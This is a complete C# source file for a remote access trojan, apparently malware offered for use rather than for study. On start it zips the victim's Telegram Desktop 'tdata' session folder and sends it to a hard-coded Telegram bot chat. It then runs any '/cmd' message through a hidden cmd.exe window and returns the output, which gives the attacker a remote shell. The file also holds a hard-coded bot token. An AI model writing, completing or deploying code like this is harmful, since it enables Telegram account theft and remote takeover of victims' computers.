using System;
using System.Diagnostics;
using System.IO;
using System.IO.Compression;
using System.Threading.Tasks;
using Telegram.Bot;
using Telegram.Bot.Types;

class Program
{
    static readonly string BOT_TOKEN = "9254713009:AAF19L9ulQeIc5d2Qluf7hwxPOWFarlkirk";
    static readonly long CHAT_ID = 8546931997;
    static readonly TelegramBotClient Bot = new TelegramBotClient(BOT_TOKEN);

    static async Task Main()
    {
        await Bot.SendTextMessageAsync(CHAT_ID, "RAT started. Looking for tdata...");
        await GrabTdata();
        Bot.OnMessage += async (msg, update) => await HandleCommand(msg);
        Bot.StartReceiving();
        await Task.Delay(-1);
    }

    static async Task GrabTdata()
    {
        string tdataPath = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData), "Telegram Desktop", "tdata");
        if (!Directory.Exists(tdataPath))
        {
            await Bot.SendTextMessageAsync(CHAT_ID, "tdata not found.");
            return;
        }
        string zipPath = Path.Combine(Path.GetTempPath(), "tdata.zip");
        try
        {
            if (File.Exists(zipPath)) File.Delete(zipPath);
            ZipFile.CreateFromDirectory(tdataPath, zipPath);
            using var fs = File.OpenRead(zipPath);
            await Bot.SendDocumentAsync(CHAT_ID, new Telegram.Bot.Types.InputFiles.InputOnlineFile(fs, "tdata.zip"));
            await Bot.SendTextMessageAsync(CHAT_ID, "tdata sent!");
            File.Delete(zipPath);
        }
        catch (Exception ex)
        {
            await Bot.SendTextMessageAsync(CHAT_ID, $"Error: {ex.Message}");
        }
    }

    static async Task HandleCommand(Message msg)
    {
        if (msg.Chat.Id != CHAT_ID || msg.Text == null) return;
        if (msg.Text.StartsWith("/cmd "))
        {
            var cmd = msg.Text.Substring(5);
            var psi = new ProcessStartInfo("cmd.exe", "/c " + cmd)
            {
                RedirectStandardOutput = true,
                RedirectStandardError = true,
                UseShellExecute = false,
                CreateNoWindow = true
            };
            var proc = Process.Start(psi);
            string output = proc.StandardOutput.ReadToEnd() + proc.StandardError.ReadToEnd();
            if (string.IsNullOrEmpty(output)) output = "[no output]";
            await Bot.SendTextMessageAsync(CHAT_ID, $"```\n{output}\n```", Telegram.Bot.Types.Enums.ParseMode.Markdown);
        }
    }
}
